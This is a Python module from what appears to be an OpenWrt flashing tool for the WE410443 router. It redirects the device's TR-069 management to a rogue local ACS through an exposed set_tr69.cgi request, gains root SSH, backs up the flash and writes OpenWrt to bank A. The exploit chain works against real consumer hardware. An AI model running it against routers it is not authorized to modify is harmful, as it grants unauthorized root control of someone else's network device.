"""End-to-end WE410443 exploit + OpenWrt flash workflow."""

from __future__ import annotations

import hashlib
import re
import secrets
import shlex
import socket
import ssl
import string
import threading
import time
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path

from . import constants as C
from .acs import AcsServer
from .dhcp import DhcpServer
from .dns import DnsServer
from .httpfiles import FileServer
from .image import (
    ImageError,
    ensure_openwrt_image,
    patch_uboot_env,
    verify_backup_bytes,
    verify_sysupgrade_bytes,
)
from .ntp import NtpServer
from .platform_net import (
    AddedIPs,
    ensure_interface_up,
    is_admin,
    nm_restore_iface,
    nm_unmanage_iface,
)
from .sshdev import DeviceSSH, SSHError, tcp_port_open


class Cancelled(Exception):
    pass


# Overrides OpenWrt's /etc/rc.button/reset: long-press (>=5s) restores the
# Wi-Fi config saved at flash time instead of factoryreset (which wipes the
# overlay). Short press still reboots like the stock script.
RESET_BUTTON_SCRIPT = """#!/bin/sh

. /lib/functions.sh

OVERLAY="$( grep ' /overlay ' /proc/mounts )"

case "$ACTION" in
pressed)
	[ -z "$OVERLAY" ] && return 0
	[ -f /etc/wireless.factory ] || return 0
	return 5
;;
released)
	if [ "$SEEN" -lt 1 ]
	then
		echo "REBOOT" > /dev/console
		sync
		reboot
	elif [ "$SEEN" -ge 5 -a -f /etc/wireless.factory ]
	then
		echo "RESTORE WIFI DEFAULTS" > /dev/console
		cp /etc/wireless.factory /etc/config/wireless
		sync
		sleep 1
		( wifi reload; sleep 2; reboot ) >/dev/console 2>&1 &
	fi
;;
esac

return 0
"""


def _make_password(n: int = 16) -> str:
    alphabet = string.ascii_letters + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(n))


def _validate_wifi(ssid: str, key: str) -> None:
    if not (1 <= len(ssid) <= 32):
        raise ValueError("SSID 长度必须为 1..32")
    if any(ord(ch) < 32 or ord(ch) > 126 or ch in "'\"\\" for ch in ssid):
        raise ValueError("SSID 含不支持字符")
    if not (8 <= len(key) <= 63):
        raise ValueError("Wi-Fi 密码长度必须为 8..63")
    if any(ord(ch) < 32 or ord(ch) > 126 or ch in "'\"\\" for ch in key):
        raise ValueError("Wi-Fi 密码含不支持字符")


class FlasherWorkflow:
    STEPS_TOTAL = 100.0

    def __init__(self, iface: str, log=None, progress=None,
                 provision_wifi: bool = True, ssid: str = C.DEFAULT_SSID,
                 wifi_key: str = C.DEFAULT_WIFI_KEY,
                 check_updates: bool = True,
                 restore_interface: bool = True):
        self.iface = iface
        self.restore_interface = restore_interface
        self._nm_unmanaged = False
        self.log_cb = log
        self.progress_cb = progress
        self.provision_wifi = provision_wifi
        self.ssid = ssid
        self.wifi_key = wifi_key
        self.check_updates = check_updates
        if provision_wifi:
            _validate_wifi(ssid, wifi_key)
        self.stop_event = threading.Event()
        self.ssh_password = _make_password(16)
        self.added = AddedIPs(iface, self._log)
        self.dhcp: DhcpServer | None = None
        self.dns: DnsServer | None = None
        self.ntp: NtpServer | None = None
        self.acs: AcsServer | None = None
        self.http: FileServer | None = None
        self.image_bytes = b""
        self.backup_path: Path | None = None
        self.flashed = False
        self.success = False
        self.error: str | None = None
        self._set_transport_blocked_log = 0.0

    # ------------------------------------------------------------------ utils
    def _log(self, msg: str, level: str = "info") -> None:
        if self.log_cb:
            try:
                self.log_cb(msg, level)
            except TypeError:
                self.log_cb(msg)

    def _progress(self, pct: float, label: str) -> None:
        if self.progress_cb:
            self.progress_cb(pct, label)

    def _check_stop(self) -> None:
        if self.stop_event.is_set():
            raise Cancelled()

    def stop(self) -> None:
        self.stop_event.set()

    # --------------------------------------------------------------- network
    def _prepare_network(self) -> None:
        # Do this before adding the static IPs. Networks managed by
        # NetworkManager can otherwise drop their DHCP lease during the
        # vendor->DHCP-client transition and flush all addresses on the NIC.
        if nm_unmanage_iface(self.iface, self._log):
            self._nm_unmanaged = True
        ensure_interface_up(self.iface)
        if not self.added.add(C.FAKE_GW, 24):
            raise RuntimeError(f"无法在 {self.iface} 上添加 {C.FAKE_GW}/24")
        for ip in C.PING_ALIASES:
            if not self.added.add(ip, 32):
                self._log(f"警告: 无法添加 {ip}/32（设备连通性检测可能失败）", "warn")
        if not self.added.add(C.OPENWRT_HOST_ALIAS, 24):
            self._log(f"警告: 无法添加 {C.OPENWRT_HOST_ALIAS}/24", "warn")

    # -------------------------------------------------------------- services
    def _start_services(self) -> None:
        self.dns = DnsServer(C.FAKE_GW, log=self._log)
        self.ntp = NtpServer(C.FAKE_GW, log=self._log)
        self.acs = AcsServer(C.FAKE_GW, C.ACS_PORT, self.ssh_password,
                             log=self._log)
        self.dns.start()
        self.ntp.start()
        self.acs.start()
        self.dhcp = DhcpServer(self.iface, C.FAKE_GW, log=self._log)
        self.dhcp.start()
        time.sleep(0.6)
        if self.dhcp.stop_event.is_set():
            raise RuntimeError(
                "DHCP 服务启动失败（端口 67 被占用或权限不足，请以管理员/root 运行）"
            )

    # ------------------------------------------------------------- TR-069 CGI
    def _ssl_context(self) -> ssl.SSLContext:
        ctx = ssl._create_unverified_context()
        try:
            ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
        except Exception:
            pass
        try:
            ctx.minimum_version = ssl.TLSVersion.TLSv1
        except Exception:
            pass
        return ctx

    def _post_set_tr69(self) -> bool:
        assert self.acs is not None
        acs_port = self.acs.actual_port or C.ACS_PORT
        acs_url = f"http://{C.FAKE_GW}:{acs_port}/acs"
        body = urllib.parse.urlencode([
            ("data", "1"),
            ("url_value", acs_url),
            ("name", "singtel"),
            ("psd", "singtel"),
            ("perival", "45"),
            ("peri_enable", "1"),
            ("crurl", ""),
        ]).encode()
        url = f"https://{C.DEVICE_IP}/cgi-bin/set_tr69.cgi"
        req = urllib.request.Request(
            url,
            data=body,
            method="POST",
            headers={
                "User-Agent": "Mozilla/5.0",
                "Referer": f"https://{C.DEVICE_IP}/",
                "Content-Type": "application/x-www-form-urlencoded",
            },
        )
        try:
            with urllib.request.urlopen(req, context=self._ssl_context(),
                                        timeout=8) as r:
                _ = r.read(200)
                self._log(f"已 POST set_tr69.cgi -> {acs_url} (HTTP {r.status})")
                self._set_transport_blocked_log = 0.0
                return True
        except Exception as e:
            now = time.time()
            if now - self._set_transport_blocked_log > 12:
                self._set_transport_blocked_log = now
                self._log(f"set_tr69.cgi 请求异常: {e}", "warn")
            return False

    # ------------------------------------------------------------- exploitation
    def _wait_and_hack(self) -> DeviceSSH:
        assert self.acs is not None and self.dhcp is not None
        self._log("等待设备… 请确认网线接在电脑以太网口和设备 LAN 口；"
                  "如果 30 秒没反应：拔插网线 / 按 WPS / 重启设备")
        self.acs.reset()
        self.dhcp.device_event.clear()
        last_hint = time.time()
        t0 = time.time()
        while True:
            self._check_stop()
            if (self.dhcp.device_event.is_set()
                    or tcp_port_open(C.DEVICE_IP, 443, 0.4)
                    or tcp_port_open(C.DEVICE_IP, 22, 0.4)):
                break
            if time.time() - last_hint > 20:
                last_hint = time.time()
                self._log("仍在等待设备 DHCP 探测…（提示：拔插网线 / 按 WPS / "
                          "重启设备）", "warn")
            if time.time() - t0 > 600:
                raise TimeoutError("等待设备 DHCP 探测超时（10 分钟）")
            time.sleep(0.4)

        self._log(f"设备已在线: {C.DEVICE_IP}，开始设置 TR-069 ACS")
        last_post = 0.0
        t1 = time.time()
        while not self.acs.done_event.is_set():
            self._check_stop()
            if time.time() - last_post >= 6:
                if tcp_port_open(C.DEVICE_IP, 443, 0.5):
                    self._post_set_tr69()
                last_post = time.time()
            if time.time() - t1 > 180:
                raise TimeoutError("等待 ACS/TR-069 会话超时（180s）")
            time.sleep(0.3)
        self._log("ACS 已下发 SSH 参数（Enable=1 / Port=22 / Interface=WAN）")

        t2 = time.time()
        while not tcp_port_open(C.DEVICE_IP, C.SSH_PORT, 0.6):
            self._check_stop()
            if time.time() - t2 > 60:
                raise TimeoutError("SSH 22 端口没有打开")
            time.sleep(0.5)

        last_err = ""
        for _ in range(8):
            self._check_stop()
            try:
                ssh = DeviceSSH(C.DEVICE_IP, C.SSH_USER, self.ssh_password,
                                C.SSH_PORT, log=self._log)
                ssh.connect(timeout=15)
                rc, out, err = ssh.exec_text("echo SSH_OK; id", timeout=15)
                if rc == 0 and "SSH_OK" in out:
                    self._log("SSH 登录成功 (root)")
                    return ssh
                last_err = f"rc={rc} out={out.strip()[:80]} err={err.strip()[:80]}"
                ssh.close()
            except Exception as e:
                last_err = str(e)
            time.sleep(2)
        raise SSHError(f"SSH 登录失败: {last_err}")

    # ------------------------------------------------------------- device checks
    def _get_env(self, ssh: DeviceSSH, name: str) -> str:
        rc, out, err = ssh.exec_retry(
            f"uboot_env --get --name {shlex.quote(name)}", timeout=15)
        out_s = out.decode("utf-8", "replace")
        err_s = err.decode("utf-8", "replace")
        if rc != 0:
            raise RuntimeError(f"读取 {name} 失败: {out_s.strip()} {err_s.strip()}")
        return out_s.strip()

    def _check_device(self, ssh: DeviceSSH) -> None:
        rc, out, _ = ssh.exec_text("cat /proc/mtd", timeout=15)
        if rc != 0:
            raise RuntimeError("无法读取 /proc/mtd")
        parts: dict[str, tuple[str, int]] = {}
        for line in out.splitlines():
            m = re.match(r'^mtd(\d+):\s+([0-9a-f]+)\s+([0-9a-f]+)\s+"([^"]+)"', line)
            if m:
                parts[m.group(4)] = (m.group(2), int(m.group(3), 16))
        required = ["Bootloader", "Config", "Factory", "Kernel", "Kernel2",
                    "RootFS2"]
        missing = [n for n in required if n not in parts]
        if missing:
            raise RuntimeError(f"设备分区不符（不像 WE410443）: 缺少 {missing}")
        ksize = int(parts["Kernel"][0], 16)
        k2size = int(parts["Kernel2"][0], 16)
        csize = int(parts["Config"][0], 16)
        if ksize != 0xFA0000 or k2size != 0xFA0000 or csize != 0x10000:
            raise RuntimeError(
                f"分区大小不符: Kernel=0x{ksize:x} Kernel2=0x{k2size:x} "
                f"Config=0x{csize:x}"
            )
        rc2, out2, _ = ssh.exec_text(
            "if [ -e /etc/openwrt_release ]; then echo OPENWRT; "
            "elif [ -x /usr/sbin/flashcp ]; then echo VENDOR; else echo UNKNOWN; fi",
            timeout=15)
        if "OPENWRT" in out2:
            raise RuntimeError("设备已经是 OpenWrt，无需再刷")
        if "VENDOR" not in out2:
            raise RuntimeError("设备不是预期的原厂固件（或缺少 flashcp）")
        # BusyBox `command -v` only handles its first argument, so test each
        # tool separately.
        rc3, out3, _ = ssh.exec_text(
            "for t in flashcp wget uboot_env dd md5sum; do "
            "command -v $t >/dev/null 2>&1 || echo MISSING:$t; done",
            timeout=15)
        missing = [ln.strip() for ln in out3.splitlines()
                   if ln.strip().startswith("MISSING:")]
        if rc3 != 0 or missing:
            raise RuntimeError(f"设备缺少必要工具: {', '.join(missing) or out3.strip()}")
        self._log("设备检查通过：WE410443 原厂固件，分区与工具正常")

    def _read_mtd2(self, ssh: DeviceSSH) -> bytes:
        last = ""
        for _ in range(4):
            self._check_stop()
            try:
                rc, out, err = ssh.exec(
                    "dd if=/dev/mtd2 bs=65536 count=1 2>/dev/null", timeout=25)
                if rc == 0 and len(out) == C.MTD_ENV_SIZE:
                    return out
                last = f"rc={rc} len={len(out)}"
            except SSHError as e:
                last = str(e)
                ssh.close()
                time.sleep(1)
        raise RuntimeError(f"读取 /dev/mtd2 失败: {last}")

    # ------------------------------------------------------------- bank switch
    def _switch_to_bank_b(self, ssh: DeviceSSH) -> DeviceSSH:
        assert self.http is not None
        self._log("设备当前不在 bank B（bootpartition!=1）；为避免覆盖正在运行"
                  "的 bank，先切换到 bank B 原厂固件", "warn")
        env64 = self._read_mtd2(ssh)
        patched = patch_uboot_env(env64, {"BootType": "3", "bootpartition": "1"})
        self._upload_and_flash_env(ssh, patched,
                                   expected={"BootType": "3", "bootpartition": "1"})
        self._log("重启到 bank B…")
        try:
            ssh.exec_text("sync; (sleep 1; reboot) >/dev/null 2>&1 & echo rebooting",
                          timeout=10)
        except SSHError:
            pass
        ssh.close()
        if self.acs:
            self.acs.reset()
        if self.dhcp:
            self.dhcp.device_event.clear()
        time.sleep(2)
        ssh2 = self._wait_and_hack()
        self._check_device(ssh2)
        bp = self._get_env(ssh2, "bootpartition")
        if bp != "1":
            ssh2.close()
            raise RuntimeError(f"切换 bank B 失败（bootpartition={bp!r}）")
        self._log("已运行在 bank B（原厂），可以安全写 bank A")
        return ssh2

    # --------------------------------------------------------------- flash env
    def _wget_verify(self, ssh: DeviceSSH, http_path: str, remote: str,
                     expected_md5: str, expected_size: int,
                     label: str) -> None:
        url = f"http://{C.FAKE_GW}:{C.FILE_PORT}{http_path}"
        last = ""
        for attempt in range(3):
            self._check_stop()
            try:
                cmd = (
                    f"rm -f {remote}; wget -O {remote} {url} >/tmp/wget.log 2>&1; "
                    f"echo WGET_RC=$?; wc -c < {remote} 2>/dev/null; "
                    f"md5sum {remote} 2>/dev/null"
                )
                rc, out, err = ssh.exec_text(cmd, timeout=150)
                if expected_md5 in out and f"WGET_RC=0" in out:
                    if str(expected_size) in out.split():
                        self._log(f"{label}: 传输校验通过 ({expected_size} bytes)")
                        return
                    # wc -c may be missing; size is implied by md5 success
                    self._log(f"{label}: 传输校验通过")
                    return
                last = (out + " " + err).strip()[-200:]
            except SSHError as e:
                last = str(e)
                ssh.close()
            time.sleep(1)
        raise RuntimeError(f"{label} 传输失败: {last}")

    def _upload_and_flash_env(self, ssh: DeviceSSH, env_bytes: bytes,
                              expected: dict[str, str]) -> None:
        assert self.http is not None
        md5 = hashlib.md5(env_bytes).hexdigest()
        self.http.files["/env.bin"] = env_bytes
        self._wget_verify(ssh, "/env.bin", "/tmp/env.bin", md5,
                          len(env_bytes), "U-Boot env")
        cmd = (
            "flashcp -v /tmp/env.bin /dev/mtd2 >/tmp/env_flash.log 2>&1; "
            "echo FLASH_RC=$?; tail -3 /tmp/env_flash.log | tr \"\\r\" \"\\n\""
        )
        rc, out, err = ssh.exec_text(cmd, timeout=30)
        if "FLASH_RC=0" not in out:
            raise RuntimeError(f"写入 mtd2 失败: {out.strip()} {err.strip()}")
        for name, want in expected.items():
            got = self._get_env(ssh, name)
            if got != want:
                raise RuntimeError(f"env 回读不符: {name}={got!r}, 期望 {want!r}")
        rc, out, err = ssh.exec_text(
            "dd if=/dev/mtd2 bs=65536 count=1 2>/dev/null | md5sum", timeout=25)
        if md5 not in out:
            raise RuntimeError("mtd2 回读 md5 不一致")
        ssh.exec_text("rm -f /tmp/env.bin /tmp/env_flash.log /tmp/wget.log",
                      timeout=10)
        self._log("env 写入并校验通过")

    # ----------------------------------------------------------------- backup
    def _backup_flash(self, ssh: DeviceSSH) -> Path:
        self._log("开始备份整片 flash（32 MiB，经 SSH 分块读取）…")
        chunks: list[bytes] = []
        for n in range(32):
            self._check_stop()
            ok = False
            last = ""
            for _ in range(4):
                try:
                    rc, out, err = ssh.exec(
                        f"dd if=/dev/mtd0 bs=1048576 skip={n} count=1 2>/dev/null",
                        timeout=45)
                    if rc == 0 and len(out) == 1048576:
                        ok = True
                        break
                    last = f"rc={rc} len={len(out)}"
                except SSHError as e:
                    last = str(e)
                    ssh.close()
                    time.sleep(1)
            if not ok:
                raise RuntimeError(f"备份 chunk {n} 读取失败: {last}")
            chunks.append(out)
            self._progress(32 + 40 * (n + 1) / 32, f"备份 flash {n + 1}/32")
        data = b"".join(chunks)
        info = verify_backup_bytes(data)
        backup_dir = Path.home() / "we410443-backups"
        backup_dir.mkdir(parents=True, exist_ok=True)
        path = backup_dir / f"we410443_backup_{datetime.now():%Y%m%d-%H%M%S}.bin"
        with open(path, "wb") as f:
            f.write(data)
            f.flush()
            import os
            os.fsync(f.fileno())
        self._log(f"备份已保存: {path}")
        self._log(f"备份校验: env_crc_ok={info['env_crc_ok']} "
                  f"BootType={info.get('env_boot')} "
                  f"bootpartition={info.get('env_bootpartition')} "
                  f"bankA={info.get('bankA')} bankB={info.get('bankB')}")
        if not info["ok"]:
            self._log("警告: 备份结构校验有异常（继续，但请保留该文件）", "warn")
        return path

    # ----------------------------------------------------------- flash OpenWrt
    def _flash_openwrt(self, ssh: DeviceSSH) -> None:
        md5 = hashlib.md5(self.image_bytes).hexdigest()
        size = len(self.image_bytes)
        self._wget_verify(ssh, "/openwrt.bin", "/tmp/ow.bin", md5, size,
                          "OpenWrt 镜像")
        self._log("写入 /dev/mtd4（bank A），约 30-90 秒…")
        cmd = (
            "rm -f /tmp/flashcp4.rc /tmp/flashcp4.log; "
            "(sh -c \"flashcp -v /tmp/ow.bin /dev/mtd4 > /tmp/flashcp4.log 2>&1; "
            "echo \\$? > /tmp/flashcp4.rc\" >/dev/null 2>&1 </dev/null &); "
            "echo started"
        )
        rc, out, err = ssh.exec_text(cmd, timeout=15)
        if "started" not in out:
            raise RuntimeError(f"无法启动 flashcp: {out} {err}")

        t0 = time.time()
        last_note = t0
        rcval: int | None = None
        while time.time() - t0 < 240:
            self._check_stop()
            try:
                rc, out, err = ssh.exec_text(
                    "cat /tmp/flashcp4.rc 2>/dev/null", timeout=10)
                if out.strip().isdigit():
                    rcval = int(out.strip())
                    break
            except SSHError:
                ssh.close()
            if time.time() - last_note > 20:
                last_note = time.time()
                self._log("  flashcp 仍在写入…")
            time.sleep(2)
        if rcval is None:
            raise RuntimeError("flashcp 超时（240s）")
        if rcval != 0:
            try:
                _, logt, _ = ssh.exec_text(
                    "cat /tmp/flashcp4.log 2>/dev/null | tr \"\\r\" \"\\n\" | tail -5",
                    timeout=10)
            except SSHError:
                logt = ""
            raise RuntimeError(f"flashcp 失败 rc={rcval}: {logt.strip()}")
        self._log("flashcp 完成，回读校验 /dev/mtd4…")
        rc, out, err = ssh.exec_text(
            f"dd if=/dev/mtd4 bs={size} count=1 2>/dev/null | md5sum",
            timeout=90)
        if md5 not in out:
            raise RuntimeError(f"mtd4 回读 md5 不一致: {out.strip()}")
        self._log("mtd4 回读 md5 一致 ✓")
        try:
            ssh.exec_text("rm -f /tmp/ow.bin /tmp/flashcp4.log /tmp/flashcp4.rc",
                          timeout=10)
        except SSHError:
            pass

    # ---------------------------------------------------------- wait OpenWrt
    def _wait_openwrt(self) -> None:
        self._log("等待 OpenWrt 启动（http://192.168.1.1/）…"
                  "首次启动会格式化 overlay，可能需要 1-3 分钟")
        t0 = time.time()
        last = t0
        url = f"http://{C.OPENWRT_IP}/"
        while True:
            self._check_stop()
            try:
                with urllib.request.urlopen(url, timeout=2) as r:
                    if r.status == 200:
                        self._log("OpenWrt 已上线 ✓")
                        return
            except Exception:
                pass
            if time.time() - t0 > 300:
                raise TimeoutError("等待 OpenWrt 上线超时（300s）")
            if time.time() - last > 20:
                last = time.time()
                self._log("  仍在等待 OpenWrt…")
            time.sleep(1)

    # ----------------------------------------------------------- provisioning
    def _provision_openwrt(self) -> None:
        if not self.provision_wifi:
            return
        self._log(f"自动配置 OpenWrt Wi-Fi AP：SSID={self.ssid!r}, WPA2")
        t0 = time.time()
        while not tcp_port_open(C.OPENWRT_IP, 22, 0.5):
            self._check_stop()
            if time.time() - t0 > 30:
                raise TimeoutError("OpenWrt SSH 22 未就绪")
            time.sleep(0.5)
        ssh = DeviceSSH(C.OPENWRT_IP, "root", "", 22, log=self._log)
        try:
            ssh.connect(timeout=15)
            cmds: list[str] = []
            for sec in ("default_radio0", "default_radio1"):
                cmds.append(f"uci set wireless.{sec}.disabled='0'")
                cmds.append(f"uci set wireless.{sec}.ssid={shlex.quote(self.ssid)}")
                cmds.append(f"uci set wireless.{sec}.encryption='psk2'")
                cmds.append(f"uci set wireless.{sec}.key={shlex.quote(self.wifi_key)}")
            cmds += ["uci commit wireless", "wifi reload", "sleep 2"]
            rc, out, err = ssh.exec_text("; ".join(cmds), timeout=40)
            if rc != 0:
                raise RuntimeError(f"uci/wifi reload 失败: {out.strip()} {err.strip()}")
            # Keep a copy of the provisioned Wi-Fi config and override the reset
            # button so a long press (>=5s) restores *these* Wi-Fi settings
            # instead of wiping the overlay and leaving Wi-Fi disabled.
            # NOTE: OpenWrt busybox has no base64 applet; use a heredoc instead.
            rcs = (
                "cp /etc/config/wireless /etc/wireless.factory && "
                "chmod 600 /etc/wireless.factory && "
                "mkdir -p /etc/rc.button && "
                "cat > /etc/rc.button/reset <<'WIFIRESET'\n"
                + RESET_BUTTON_SCRIPT
                + "WIFIRESET\n"
                "chmod +x /etc/rc.button/reset && sync"
            )
            rc, out, err = ssh.exec_text(rcs, timeout=20)
            if rc != 0:
                self._log(f"警告: 写入 Wi-Fi 重置默认失败: {out.strip()} {err.strip()}",
                          "warn")
            else:
                self._log("已保存 Wi-Fi 默认值：长按 reset 键 5 秒可恢复本次刷机设置的 Wi-Fi")
            rc, out, err = ssh.exec_text("iwinfo | head -8", timeout=15)
            for line in out.splitlines():
                if line.startswith("phy") and "ESSID" in line:
                    self._log("  " + line.strip())
            self._log(f"Wi-Fi 已配置：SSID {self.ssid!r} / 密码 {self.wifi_key}")
        finally:
            ssh.close()

    # ------------------------------------------------------------------- run
    def run(self) -> None:
        ssh: DeviceSSH | None = None
        try:
            if not is_admin():
                self._log("警告: 当前不是管理员/root，端口 67/53/123 和 IP 配置"
                          "可能失败", "warn")
            self._progress(2, "配置电脑网络接口")
            self._prepare_network()
            self._progress(5, "启动 DHCP/DNS/NTP/ACS 服务")
            self._start_services()
            self._progress(8, "检查/下载 OpenWrt 镜像")
            image_path, release = ensure_openwrt_image(
                self._log, check_updates=self.check_updates)
            data = image_path.read_bytes()
            info = verify_sysupgrade_bytes(data)
            if info["sha256"] != release["sha256"]:
                raise ImageError("镜像 sha256 与预期不符")
            self.image_bytes = data
            self._log(f"镜像校验通过: {len(data)} bytes, uImage size=0x{info['uimage']['size']:x}")
            assert self.acs is not None
            self.http = FileServer(C.FAKE_GW, C.FILE_PORT,
                                   {"/openwrt.bin": data}, log=self._log)
            self.http.start()
            time.sleep(0.3)

            self._progress(12, "等待设备并获取 SSH")
            ssh = self._wait_and_hack()

            self._progress(20, "检查设备")
            self._check_device(ssh)
            bp = self._get_env(ssh, "bootpartition")
            self._log(f"当前 env: BootType={self._get_env(ssh, 'BootType')}, "
                      f"bootpartition={bp}")

            if bp != "1":
                self._progress(24, "先切换到 bank B")
                ssh = self._switch_to_bank_b(ssh)

            self._progress(32, "备份整片 flash")
            self.backup_path = self._backup_flash(ssh)

            self._progress(73, "准备 bootpartition=0 的 U-Boot env")
            env64 = self._read_mtd2(ssh)
            final_env = patch_uboot_env(
                env64, {"BootType": "3", "bootpartition": "0"})

            self._progress(76, "写入 OpenWrt 到 bank A")
            self._flash_openwrt(ssh)

            self._progress(88, "写入 U-Boot env (bootpartition=0)")
            self._upload_and_flash_env(
                ssh, final_env, expected={"BootType": "3", "bootpartition": "0"})

            self._progress(92, "重启进入 OpenWrt")
            self._log("sync + reboot…")
            try:
                ssh.exec_text(
                    "sync; (sleep 1; reboot) >/dev/null 2>&1 & echo rebooting",
                    timeout=10)
            except SSHError as e:
                self._log(f"reboot 连接中断（正常）: {e}", "warn")
            ssh.close()
            ssh = None
            self.acs.reset()
            self.dhcp.device_event.clear()  # type: ignore[union-attr]

            self._wait_openwrt()
            self.flashed = True

            if self.provision_wifi:
                self._progress(96, "配置 OpenWrt Wi-Fi")
                try:
                    self._provision_openwrt()
                except Exception as e:
                    self._log(f"刷写成功，但自动配置 Wi-Fi 失败: {e}"
                              "（可进 LuCI 手动配置）", "warn")

            self._progress(100, "完成")
            self.success = True
            self._log("=== 完成：OpenWrt 已安装，浏览器打开 "
                      f"http://{C.OPENWRT_IP}/ ===", "success")
            if self.backup_path:
                self._log(f"原厂备份: {self.backup_path}")
        except Cancelled:
            self._log("已取消", "warn")
        except Exception as e:
            self.error = str(e)
            self._log(f"失败: {e}", "error")
        finally:
            for srv in (self.http, self.acs, self.dhcp, self.dns, self.ntp):
                if srv is not None:
                    try:
                        srv.close()
                    except Exception:
                        pass
            if ssh is not None:
                ssh.close()
            keep = {C.OPENWRT_HOST_ALIAS} if self.flashed else set()
            try:
                self.added.cleanup(keep=keep)
            except Exception:
                pass
            if self._nm_unmanaged and self.restore_interface:
                nm_restore_iface(self.iface, self._log)
                self._nm_unmanaged = False
            if self.flashed:
                self._log(f"保留管理 IP {C.OPENWRT_HOST_ALIAS}/24，可直接访问 "
                          f"http://{C.OPENWRT_IP}/")
